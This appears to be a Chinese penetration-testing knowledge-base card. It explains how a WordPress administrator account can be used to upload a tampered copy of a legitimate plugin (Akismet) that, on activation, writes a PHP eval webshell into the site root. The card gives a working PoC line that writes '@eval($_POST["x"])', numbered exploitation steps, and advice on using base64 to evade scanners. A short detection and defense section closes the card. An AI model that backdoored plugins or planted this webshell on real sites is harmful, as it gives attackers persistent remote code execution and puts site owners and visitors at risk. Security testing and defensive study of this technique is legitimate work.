---
id: web-generic-file-upload-wordpress-admin-malicious-plugin-file-put-contents-webshell
title: WordPress 后台上传篡改后的合法插件：激活时 file_put_contents 经相对路径把一句话写到 Web 目录
type: scenario
domain: web
path: web/generic/file-upload
technique: wordpress-admin-plugin-file-put-contents-webshell
tags:
- wordpress
- php
- webshell
- file-upload
- plugin
- admin
- file-put-contents
- pentest
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-13'
updated: '2026-12-13'
verification:
  verified_by: V1194
  verified_at: '2026-12-13T22:45:40+08:00'
  notes: 已对照原文与18张图片核对；修正写入文件名：原文正文与访问截图均为../llll.php（图08代码截图为../1111.php的变体），phpinfo探测文件为../aaaa.php；WordPress 4.6.9为测试环境版本未填affected_versions；未复跑
url: /docs/web/generic/file-upload/web-generic-file-upload-wordpress-admin-malicious-plugin-file-put-contents-webshell/
draft: false
kb_aliases:
- WP 恶意插件上马
- 修改插件写马
- 插件激活执行 file_put_contents
- WordPress 无上传点上马
---

## 一句话结论

拿到 WordPress 管理员后，即使媒体上传校验严格、插件编辑器 404，也可以下载一个正常插件，在其 PHP 文件中插入 `file_put_contents("../llll.php", base64_decode('...'))`，重新打包为合法插件上传并激活；插件被 WordPress 加载时以 Web 进程身份执行写入，用 `../` 相对路径把一句话落到站点根目录，访问即得 WebShell。

## 原理

- WordPress 后台「插件 → 安装插件 → 上传插件」接受带合法插件头的 zip，安装到 `wp-content/plugins/` 并可激活；插件 PHP 由 WordPress 进程加载执行，等于以 Web 服务账户获得代码执行。
- 因此不需要媒体库上传点，也不需要主题/插件编辑器：把任意合法插件的一个 PHP 文件改造成「加载/激活时执行 file_put_contents」，就能让服务器自己把文件写到攻击者指定的位置。
- `file_put_contents` 的相对路径以 PHP 进程的当前工作目录为基准（与 Web 服务器/PHP-FPM 配置有关，wp-admin 入口下通常可回退到站点根）。原文先用 phpinfo() 写 `../aaaa.php` 探测落点（逐个尝试 `../`、`../../` 等层数），最终 `../llll.php` 成功把一句话写到站点根。
- 插件安装成功并激活后，写入动作由插件代码在 WordPress 进程内执行，落点可控、文件内容可控；由于最终 shell 不在插件目录而在站点根，既方便访问，也不受插件目录可能的执行限制影响。
- 写入内容用 base64 编码后由 `base64_decode` 还原，静态文件里不出现明文一句话特征，降低主机杀软/静态扫描命中（混淆与连接方式见关联卡）。

## 触发条件

- 已获得 WordPress 管理员权限（原文经 wpscan 枚举用户名 + 弱口令爆破进入后台）。
- 管理员具备安装/激活插件能力（未设置 `DISALLOW_FILE_MODS` 等常量，上传插件入口可用）。
- `wp-content/plugins/` 可写（插件安装本身要求），且目标写入目录（通常站点根）对 Web 进程可写。
- 能上传 zip 并触发插件加载/激活（上传后激活即可）。

## 利用步骤

1. 从官方插件目录下载一个正常插件（原文用 Akismet），解压。
2. 在插件主 PHP 文件合适位置插入写入代码，先用 phpinfo() 探测落点，再换成一句话：
   `file_put_contents("../llll.php", base64_decode('<base64 后的一句话>'));`
3. 重新压缩为 zip（保留插件目录结构与合法插件头），wp-admin → 插件 → 安装插件 → 上传插件 → 安装并激活。
4. 插件被加载/激活时执行 file_put_contents；若路径不对，按 phpinfo() 显示的 cwd 调整 `../` 层数，直到文件落到站点根可访问路径。
5. 访问 `http://target/llll.php` 验证执行（原文返回自定义标记 `css_conf`），再用 webshell 客户端连接。

## PoC

```php
// 在合法插件 PHP 文件（如 akismet.php）中插入；内容可换成 base64 后的一句话
file_put_contents("../llll.php", '<?php @eval($_POST["x"]);?>');
```

```text
zip 结构：akismet/akismet.php（已插入写入代码）+ 插件其它文件
wp-admin → Plugins → Add New → Upload Plugin → 上传 zip → Activate
GET /llll.php → 自定义标记（原文 css_conf），随后客户端连接
```

原文在 wp-admin 入口下用 `../llll.php` 落到站点根；不同环境下先写 phpinfo() 探测 cwd 再调整相对路径。

## 变体与关联

- 与 [[web-generic-file-upload-wordpress-admin-plugin-zip-upgrade-webshell]] 的区别：该卡利用「zip 解压到 wp-content/upgrade、安装失败也留文件」；本卡是合法插件安装成功，由插件代码主动 `file_put_contents` 写马，落点可由攻击者选到站点根，不依赖 upgrade 目录可执行。
- 插件编辑器（Plugin Editor）被禁用或 404 时本手法同样可用；若编辑器可用，也可直接改主题/插件文件写马，见 [[web-php-wordpress-admin-weak-password-theme-editor-rce]]。
- 后台入口获取（wpscan 枚举用户名 + 弱口令/XML-RPC 爆破）见 [[pentest-initial-access-wordpress-xmlrpc-multicall-bruteforce]]。
- 写入载荷的混淆与受限网络下的连接方式见 [[pentest-c2-webshell-obfuscated-base64-relay-proxy-cookie]]。

## 检测与防御

- 检测：监控 `wp-content/plugins/` 下新增/变更的插件文件，静态扫描插件代码中的 `file_put_contents`/`base64_decode`/`eval` 组合；审计 `action=upload-plugin` 上传请求与随后的新文件写入；站点根新增 `.php` 文件告警。
- 防御：`define('DISALLOW_FILE_MODS', true);` 禁止后台安装/编辑插件与主题；管理员强口令 + 2FA；Web 目录禁止脚本写入/执行（站点根只读）；插件目录只读并做完整性校验。
- 响应：隔离新增 php 文件、比对插件目录完整性、审计管理员账户与登录日志，排查同源写入的其它文件。
